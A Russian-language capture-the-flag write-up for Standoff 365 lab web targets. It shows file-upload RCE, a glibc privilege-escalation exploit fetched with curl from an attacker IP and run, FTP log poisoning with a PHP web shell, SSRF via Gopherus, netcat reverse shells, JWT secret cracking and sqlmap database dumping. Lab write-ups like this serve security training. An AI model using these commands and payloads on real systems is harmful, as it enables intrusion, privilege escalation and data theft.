# Standoff 365 Write-up

## WEB 1

### web-1-1 Удаленное выполнение кода (RCE) на узле `library.edu.stf`

1. Подготовить файл `php-shell.php.png`.
2. Включить прослушиватель в `netcat`:
   ```bash
   nc -lvnp 9001
   ```
3. Использовать уязвимость [CVE-2023-2068 (PoC)](https://wpscan.com/vulnerability/58f72953-56d2-4d86-a49b-311b5fc58056/).
4. Поймать запрос на загрузку в **Burp Suite** (Interceptor) и отправить в **Repeater**.
5. Изменить формат файла на `.php` и добавить `text/x-php` в поддерживаемые форматы при загрузке:

<img width="764" height="222" alt="Burp Suite Request" src="https://github.com/user-attachments/assets/87c6d4d8-f57b-411d-96cc-96f868324388" />

6. В меню библиотеки найти загруженный файл и перейти по нему.
7. Получаем реверс-шелл в `nc`.
8. Читаем флаг:
   ```bash
   /home/rceflag
   ```

---

### web-1-2 Локальное повышение привилегий (LPE) на узле `library.edu.stf`

1. Улучшим шелл до интерактивного:
   ```bash
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   ```
2. Найдем библиотеки, установленные на системе, и обратим внимание на версию **GNU C Library (glibc)**.
3. Используем эксплойт [CVE-2023-4911 (Looney Tunables PoC)](https://github.com/NishanthAnand21/CVE-2023-4911-PoC).
4. Поднимаем локальный HTTP-сервер на своей машине для передачи файлов:
   ```bash
   python3 -m http.server 9002
   ```
5. На машине жертвы переходим в `/tmp`, скачиваем и запускаем эксплойт:
   ```bash
   cd /tmp
   curl -O http://ВАШ_IP:9002/exploit.c
   curl -O http://ВАШ_IP:9002/genlib.py
   chmod +x genlib.py
   python3 genlib.py
   gcc exploit.c -o exp
   chmod +x exp
   ./exp
   ```
6. Получаем права `root` и читаем флаг:
   ```bash
   /home/lpeflag
   ```

---

## WEB 2

### web-2-1 Включение локальных файлов (LFI) на узле `www.edu.stf`

1. Фаззим директории сайта:
   ```bash
   ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "http://10.124.1.235/FUZZ"
   ```
2. Находим `index.php`, а внутри него — подключение скрипта:
   ```html
   <script src="/assets/getLoad.js"></script>
   ```
3. В скрипте находим API-эндпоинт для чтения файлов:
   ```text
   /api/read.php?file=/opt/cpu.txt
   ```
4. Читаем флаг через найденный LFI:
   ```text
   /api/read.php?file=/etc/pt.flag
   ```

---

### web-2-2 Удаленное выполнение кода (RCE) на узле `www.edu.stf`

1. С помощью `nmap` находим открытый FTP-порт:
   ```text
   21/tcp open  ftp     vsftpd 3.0.3
   ```
2. Проверяем доступность логов FTP через найденную ранее уязвимость LFI:
   ```text
   /api/read.php?file=/var/log/vsftpd.log
   ```
3. Пробуем подключиться по FTP через терминал и убеждаемся, что наши попытки входа записываются в лог:
   ```text
   [pid 1131025] [123]
   ```
4. Проводим **Log Poisoning**: подключаемся к FTP и передаём PHP-веб-шелл в качестве логина (пароль любой):
   ```bash
   ftp 10.124.1.235
   ```
   Вводим логин:
   ```php
   <?php system($_REQUEST['cmd']); ?>
   ```
5. Передаём команду через параметр `&cmd=` в URL:
   ```text
   /api/read.php?file=/var/log/vsftpd.log&cmd=id
   ```
   В ответе видим результат выполнения команды:
   ```text
   [pid 1131162] [uid=33(www-data) gid=33(www-data) groups=33(www-data)]
   ```

6. Получаем полноценный реверс-шелл (сгенерировать полезную нагрузку можно через [Reverse Shell Generator](https://revshells.com)):

<img width="1217" height="895" alt="Reverse Shell Generator" src="https://github.com/user-attachments/assets/3ad7642e-fec9-40d1-a933-f223ddde0bf7" />

   - На своей машине запускаем слушатель `nc -lvnp 9001`.
   - Повторяем шаг 4 (если лог очистился или нужно заново записать пейлоад).
   - Подставляем в параметр `&cmd=` реверс-шелл в **URL-кодировке**.
   - Получаем шелл и читаем флаг:
     ```bash
     /home/rceflag
     ```

---
### web-2-3 Локальное повышение привилегий (LPE) на узле `www.edu.stf`

1. Стабилизируем шелл:
   ```bash
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   ```
   > В подсказках у нас говорится про ту же CVE-2023-4911, что и в web-1, но сам компилятор `gcc` нам недоступен.

2. Берем готовый скрипт на питоне [cve-2023-4911](https://github.com/kernelkrise/cve-2023-4911).
3. Грузим на атакуемую машину и даем права.
4. Запускаем и видим вывод с ошибкой:

<img width="913" height="404" alt="image" src="https://github.com/user-attachments/assets/1b37e981-f94d-4a1e-8f82-8a677738e830" />

5. Уязвимость жестко прописывает в таблице соответствия `ld.so` идентификаторы сборок и смещения в памяти. Идентификатор сборки для этой цели отсутствует в таблице. Решение: добавить его вручную с правильным значением смещения:
   ```python
   "35b410ef6ccdab4a7edeb2fdf801b8b65e8d19cc": 561,
   ```
<img width="706" height="119" alt="image" src="https://github.com/user-attachments/assets/4b4fbbb7-5c69-4063-b697-0596eeed0136" />


<img width="959" height="627" alt="image" src="https://github.com/user-attachments/assets/a681ae31-9752-40fa-b072-4e9f6470001c" />

6. Получаем рута и флаг /home/lpeflag


## WEB 3

### web-3-1 Подделка запроса со стороны сервера (SSRF) на узле `utils.edu.stf`

В URL самой программы просто указываем `http://127.0.0.1:9732` и получаем флаг.

---

### web-3-2 Подделка запроса со стороны сервера (SSRF) на узле `utils.edu.stf`

Пофаззив директории, можно найти `/info.php`, а оттуда узнать используемый API — `Server API FPM/FastCGI`.

1. В подсказках сказано про `gopher`-запросы. Поискав, находим инструмент [Gopherus](https://github.com/tarunkant/Gopherus).
   Проверяем через существующий PHP-файл — в нашем случае мы точно знаем про `utils.edu.stf/convert.php`.
2. Генерируем пейлоад:

<img width="933" height="494" alt="image" src="https://github.com/user-attachments/assets/17861253-6a98-4284-b6ca-6c059a73d42a" />

3. Проверяем выполнение через `file:///tmp/id.txt`:

<img width="561" height="163" alt="image" src="https://github.com/user-attachments/assets/e7f2d226-6d85-42d3-a3cf-7891a98649c3" />

4. Мы можем записывать и вызывать файлы — прокинем рев-шелл.
5. Поднимаем сервер на Python и скачиваем шелл через Gopherus:
   ```bash
   curl -o /tmp/shell.php http://YOUR_IP:PORT/shell.php
   ```
6. На своем ПК запускаем прослушиватель:
   ```bash
   nc -lvnp 6767
   ```
7. Последним шагом в Gopherus указываем:
   ```text
   /var/www/html/convert.php
   php /tmp/shell.php
   ```
8. Получаем шелл и флаг.

---

## WEB 4

### web-4 Удаленное выполнение кода (RCE) на узле `shop.edu.stf`

1. Находим `http://10.124.1/index.php` со слабой проверкой пароля.
2. Заходим с помощью логина и пароля, указав `;` и `;`.
3. Заходим в профиль и видим смену аватара пользователя.
4. [PoC](https://www.exploit-db.com/exploits/50106) — ознакамливаемся со вторым PoC.
5. Делаем похожий запрос в Burp:

<img width="743" height="598" alt="image" src="https://github.com/user-attachments/assets/1db61b4f-8c5a-4b2c-afca-651a41cc54d8" />

6. Получаем RCE.
7. Делаем запрос через наш шел и получаем флаг:
   ```text
   http://shop.edu.stf/assets/img/Profile_Uploaded/rev2.php?rev=/home/rceflag
   ```

## WEB 5

### web-5 Внедрение SQL-кода (SQLi) на узле `tokenizer.edu.stf`

1. Получаем JWT и прогоняем через [JWT.io](https://www.jwt.io/).
2. Фаззим директории и находим `http://10.124.1/check.php`, в котором не хватает JWT.
3. Подставляем JWT из 1-го шага и попадаем в директорию — это указывает на то, что в JWT зашит путь к ней (check.php?jwt=eyJ0eXAiOiJ...).
4. Чтобы изменить путь, нам нужен ключ (`secret`). Брутим его через `hashcat` по стандартной маске `?a?a?a?a?a?a?a`, сохраним его в txt:
   ```bash
   hashcat -a 3 -m 16500 /ПУТЬ_К/jwt.txt ?a?a?a?a?a?a?a -i --increment-min=4
   ```
5. Получаем `secret` и подставляем в [JWT.io](https://www.jwt.io/) — теперь мы имеем LFI.
6. Смотрим файлы в `/var/www/html` и находим `supersecretadminloginyoullneverguess.php`.
7. Заходим под учетными данными `admin:admin`.
8. Копируем из Burp наш POST-запрос и сохраняем его в файл `test` для `sqlmap`:

<img width="1715" height="398" alt="image" src="https://github.com/user-attachments/assets/1ecdb527-60d6-4582-8235-cb1a8a846da8" />

9. Перебираем базы данных:
   ```bash
   sqlmap -r test --level=5 --risk=3 --dbs --batch --random-agent --threads=10
   ```
10. Находим базу `public` и смотрим её таблицы:
    ```bash
    sqlmap -r test --level=5 --risk=3 --tables -D public --batch --random-agent --threads=10
    ```
    ```text
    +--------------+
    | clients_data |
    | secret       | <-------- То, что нам нужно
    | w5out        |
    | zz           |
    +--------------+
    ```
11. Смотрим колонки таблицы `secret`:
    ```bash
    sqlmap -r test --level=5 --risk=3 --columns -D public -T secret --batch
    ```
    ```text
    +--------+--------+
    | Column | Type   |
    +--------+--------+
    | flag   | bpchar | <--------- Оно
    | id     | int4   |
    +--------+--------+
    ```
12. Дампим таблицу и получаем флаг:
    ```bash
    sqlmap -r test --level=5 --risk=3 --dump -D public -T secret --batch
    ```
